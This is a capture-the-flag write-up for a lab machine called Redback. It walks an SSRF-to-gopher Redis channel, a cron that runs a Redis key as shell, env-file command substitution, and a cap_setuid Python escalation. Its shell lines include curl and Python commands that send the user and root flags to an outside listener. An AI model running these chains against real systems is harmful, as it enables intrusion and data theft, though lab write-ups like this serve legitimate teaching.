## The box

Redback is a hard Linux machine: nginx plus Rails 7.1.6 in development mode running a Camaleon CMS, with a Redis cache behind it. The chain is an SSRF that becomes a blind gopher channel into Redis, a config polling cron that sources remote state as shell, a group writable env file sourced by a higher privileged cron, and a Python binary with cap_setuid as the final hop.

## Recon

The Rails environment page gives the whole stack away in one request, and the preview endpoint is an SSRF that echoes text bodies:

```bash
$ curl -s http://10.10.102.138/rails/info/properties
Rails 7.1.6, development, sqlite3, app root /opt/redback/cms
$ curl -s "http://10.10.102.138/ajax?action_name=preview&url=http://10.10.0.186:8891/"
<div class='preview-card'><pre>RB-OK</pre></div>
```

![the SSRF echo in a real browser](images/redback/ssrf_preview.png)

The scheme allowlist is checked on the initial URL only, and followlocation never re-validates, so my redirector 302s the fetch into gopher://127.0.0.1:6379. The loopback-only health endpoint leaks the Redis password through the same SSRF:

```bash
{"status":"ok","services":{"redis":{"url":"redis://:R3dis_Int3rnal_c4che@127.0.0.1:6379/0"}}}
```

![the internal health endpoint leaking the redis password](images/redback/health_json.png)

## The config poller

With AUTH verified by a CLIENT PAUSE timing test, the slowlog tap shows what talks to Redis: every 60 seconds a cron job reads the app:config key. That cron then sources the value as a shell script:

```bash
* * * * * www-data /opt/redback/scripts/cache_refresh.sh
config=$(redis-cli GET app:config)
printf '%s\n' "$config" > /tmp/.app_config
. /tmp/.app_config
```

```bash
$ SET app:config "id > /opt/redback/cms/public/pwn.txt"
$ curl -s http://10.10.102.138/pwn.txt
uid=33(www-data) gid=33(www-data) groups=33(www-data),1001(devops)
```

![the gopher channel, the poller, and the www-data RCE](images/redback/t2_rce.png)

## User flag, env poisoning

www-data sits in devops, and /opt/redback/config/app.env is group writable by devops. A deploy cron runs every three minutes and sources that file, so a command substitution in an env line executes as deploy:

```bash
$ LOG_LEVEL=info$(cat /home/deploy/user.txt | curl -X POST --data-binary @- http://10.10.0.186:8898/uf)
$ # exfil listener:
nestcon{redback_user_7e8f27d33e50}
```

## Root, the cap_setuid python

/usr/local/bin/python3-priv is deploy-only Python with cap_setuid=ep. The same env line, one more tick, calls os.setuid(0) and exfils the root flag:

```bash
$ LOG_LEVEL=info$(/usr/local/bin/python3-priv -c 'import os,urllib.request;os.setuid(0);...')
$ # exfil listener:
nestcon{redback_root_5816a0a7f3ba}
```

![the cap_setuid python exfiltrating the root flag](images/redback/t3_root.png)

Generic patterns this box teaches: an SSRF plus gopher plus Redis is a blind command channel once you have the slowlog readback, a config polling cron that sources remote state is an execution sink, a group writable env file sourced by a higher privileged cron turns into a command substitution privesc, and getcap on non-standard binaries is always worth the check.
